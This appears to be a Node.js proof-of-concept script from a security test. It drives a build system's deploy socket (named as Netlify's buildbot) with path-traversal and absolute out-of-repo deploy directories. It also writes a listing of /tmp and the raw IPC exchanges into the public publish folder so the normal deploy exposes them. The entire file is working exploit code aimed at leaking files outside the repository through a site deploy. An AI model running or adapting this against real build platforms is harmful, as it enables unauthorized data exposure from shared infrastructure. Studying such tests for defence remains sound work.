// SECURITY TEST 65500 - run B helper: performs buildbot deploy IPC calls in a detached session and
// records every byte of the exchange into the publish dir (so the normal deploy publishes it).
'use strict';
const fs = require('node:fs');
const net = require('node:net');
const crypto = require('node:crypto');

const OUT = process.argv[2];       // absolute path inside /opt/build/repo/public/
const LEAK = process.argv[3];      // absolute path of the out-of-repo control dir
const NONCE = process.argv[4] || ('sec65500b-' + crypto.randomBytes(6).toString('hex'));
const R = { nonce: NONCE, helperPid: process.pid, started: new Date().toISOString(), probes: [] };
function flush() { try { fs.writeFileSync(OUT, JSON.stringify(R, null, 2)); } catch (e) {} }
flush();

function probe(name, payload, timeoutMs) {
  return new Promise((resolve) => {
    const res = { name, payload, sent: false, chunks: [], raw: '', parsed: null, error: null, why: null, t0: Date.now() };
    let sock;
    try { sock = net.createConnection({ path: '/tmp/netlify-buildbot-socket' }); }
    catch (e) { res.error = 'create:' + e.message; resolve(res); return; }
    let done = false;
    const finish = (why) => { if (done) return; done = true; res.why = why; res.ms = Date.now() - res.t0; res.raw = res.chunks.join('').slice(0, 60000); try { res.parsed = JSON.parse(res.raw); } catch (e) {} R.probes.push(res); flush(); try { sock.destroy(); } catch (e) {} resolve(res); };
    const timer = setTimeout(() => finish('timeout'), timeoutMs || 60000);
    sock.on('connect', () => { res.connected = true; flush(); try { sock.write(JSON.stringify(payload)); res.sent = true; flush(); } catch (e) { res.error = 'write:' + e.message; clearTimeout(timer); finish('write_error'); } });
    sock.on('data', (d) => { const s = d.toString('utf8'); res.chunks.push(s); flush(); });
    sock.on('error', (e) => { res.error = 'sock:' + ((e && (e.code || e.message)) || 'error'); clearTimeout(timer); finish('error'); });
    sock.on('close', () => { clearTimeout(timer); finish('closed'); });
  });
}

(async () => {
  R.tmp = (() => { try { return fs.readdirSync('/tmp').join(','); } catch (e) { return 'ERR:' + e.message; } })();
  // baseline 1: valid in-repo publish dir
  await probe('baseline_public', { action: 'deploySite', deployDir: 'public', environment: [] }, 60000);
  // baseline 2: out-of-repo absolute control dir
  await probe('abs_leak', { action: 'deploySite', deployDir: LEAK, environment: [] }, 60000);
  // target: traversal relative to repository root
  await probe('rel_leak', { action: 'deploySite', deployDir: '../../../tmp/sec65500_leak', environment: [] }, 60000);
  // and await-live variant
  await probe('rel_leak_wait', { action: 'deploySiteAndAwaitLive', deployDir: '../../../tmp/sec65500_leak', environment: [] }, 90000);
  R.finished = new Date().toISOString();
  flush();
  fs.writeFileSync(OUT.replace(/\.json$/, '.done'), R.finished);
  process.exit(0);
})().catch((e) => { R.fatal = String(e && e.stack || e); flush(); process.exit(1); });
